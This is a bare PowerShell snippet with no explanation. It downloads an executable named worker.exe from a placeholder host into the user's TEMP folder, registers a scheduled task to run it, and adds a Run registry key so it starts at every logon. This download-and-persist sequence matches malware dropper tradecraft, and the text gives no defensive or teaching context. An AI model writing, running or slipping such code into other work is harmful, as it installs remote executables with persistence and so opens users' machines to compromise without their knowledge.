$dst = "$env:TEMP\worker.exe"
Invoke-WebRequest -Uri 'https://download.example.invalid/worker.exe' -OutFile $dst
$action = New-ScheduledTaskAction -Execute $dst
Register-ScheduledTask -TaskName 'Worker' -Action $action
New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name Worker -Value $dst
